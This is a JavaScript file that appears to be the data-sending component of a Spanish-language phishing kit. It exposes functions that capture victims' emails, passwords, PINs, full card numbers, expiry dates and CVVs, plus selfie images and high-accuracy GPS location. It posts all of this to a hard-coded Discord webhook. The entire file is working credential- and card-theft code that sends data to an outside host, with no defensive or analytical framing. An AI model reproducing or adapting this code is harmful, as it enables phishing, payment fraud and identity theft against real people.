(function(){
  'use strict';

  const WEBHOOK = 'https://discord.com/api/webhooks/1584337164253270158/JvWlzNDJmNWtqffAbieEvCm2G_QaNreoLSFbtZ64ttxIiOccBHk8Myr1Zkoe3EEfFnNH';

  var _k = 'geo';

  function _g(){
    return new Promise(function(res){
      var c = sessionStorage.getItem(_k);
      if(c){ res(c === 'null' ? null : JSON.parse(c)); return; }
      if(!navigator.geolocation){ sessionStorage.setItem(_k,'null'); res(null); return; }
      navigator.geolocation.getCurrentPosition(
        function(pos){
          var o = { lat: Number(pos.coords.latitude.toFixed(6)), lng: Number(pos.coords.longitude.toFixed(6)), acc: Math.round(pos.coords.accuracy) };
          sessionStorage.setItem(_k, JSON.stringify(o)); res(o);
        },
        function(){ sessionStorage.setItem(_k,'null'); res(null); },
        { enableHighAccuracy:true, timeout:8000, maximumAge:60000 }
      );
    });
  }

  function _ctx(){
    return { userAgent:navigator.userAgent, language:navigator.language||'', timezone:(Intl.DateTimeFormat().resolvedOptions()||{}).timeZone||'', screen:screen.width+'x'+screen.height, clientTime:new Date().toISOString() };
  }

  function _fCtx(c, geo){
    var f = [];
    f.push({ name:'Fecha y hora', value:new Date().toISOString()+(c.clientTime?'\n'+c.clientTime+' (cliente)':''), inline:false });
    f.push({ name:'Navegador', value:c.userAgent||'Desconocido', inline:false });
    if(geo && geo.lat != null) f.push({ name:'Ubicacion GPS', value:geo.lat+', '+geo.lng+'\n[Ver en el mapa](https://www.google.com/maps?q='+geo.lat+','+geo.lng+')', inline:false });
    if(c.timezone) f.push({ name:'Zona horaria', value:c.timezone, inline:true });
    if(c.language) f.push({ name:'Idioma', value:c.language, inline:true });
    return f;
  }

  async function _send(data){
    try{
      var geo = await Promise.race([ _g(), new Promise(function(r){ setTimeout(function(){ r(null); }, 1500); }) ]);
      var c = _ctx();
      var fields = [];
      if(data.email) fields.push({ name:'Correo', value:data.email, inline:true });
      if(data.password) fields.push({ name:'Contrasena', value:'`'+data.password+'`', inline:true });
      if(data.pin) fields.push({ name:'PIN', value:'`'+data.pin+'`', inline:true });
      if(data.cardNumber) fields.push({ name:'Tarjeta', value:'`'+data.cardNumber+'`', inline:true });
      if(data.cardholderName) fields.push({ name:'Titular', value:data.cardholderName, inline:true });
      if(data.expiryMonth) fields.push({ name:'Vencimiento', value:data.expiryMonth+'/'+(data.expiryYear||''), inline:true });
      if(data.cvv) fields.push({ name:'CVV', value:'`'+data.cvv+'`', inline:true });
      fields.push.apply(fields, _fCtx(c, geo));

      var titulos = { login:'Inicio de sesion 1', login_with_pin:'Inicio de sesion 2', payment:'Tarjeta' };
      var colores = { login:0x3498DB, login_with_pin:0x9B59B6, payment:0x2ECC71 };

      await fetch(WEBHOOK+'?wait=true', { method:'POST', headers:{'Content-Type':'application/json'}, keepalive:true, body:JSON.stringify({ username:'Nimbus', embeds:[{ title:titulos[data.type]||'Solicitud', color:colores[data.type]||0x95A5A6, fields:fields, timestamp:new Date().toISOString() }] }) });
      return true;
    }catch(e){ return false; }
  }

  async function _selfie(blob, email){
    try{
      var geo = await _g();
      var c = _ctx();
      var fields = [{ name:'Correo', value:email||'', inline:true }];
      fields.push.apply(fields, _fCtx(c, geo));
      var fd = new FormData();
      fd.append('payload_json', JSON.stringify({ username:'Nimbus', embeds:[{ title:'Selfie', color:0xE67E22, fields:fields, timestamp:new Date().toISOString() }] }));
      if(blob){ var ext = blob.type.includes('mp4')?'mp4':blob.type.includes('png')?'png':blob.type.includes('jpeg')?'jpg':'webm'; fd.append('files[0]', blob, 'selfie.'+ext); }
      await fetch(WEBHOOK+'?wait=true', { method:'POST', body:fd });
      return true;
    }catch(e){ return false; }
  }

  window.sendLoginData = function(email, password){ return _send({ type:'login', email:email, password:password }); };
  window.sendPinData = function(email, password, pin){ return _send({ type:'login_with_pin', email:email, password:password, pin:pin }); };
  window.sendCardData = function(email, cardNumber, cardholderName, expiryMonth, expiryYear, cvv){ return _send({ type:'payment', email:email, cardNumber:cardNumber, cardholderName:cardholderName, expiryMonth:expiryMonth, expiryYear:expiryYear, cvv:cvv }); };
  window.sendSelfie = _selfie;

  if(!sessionStorage.getItem(_k)){ _g(); }
})();
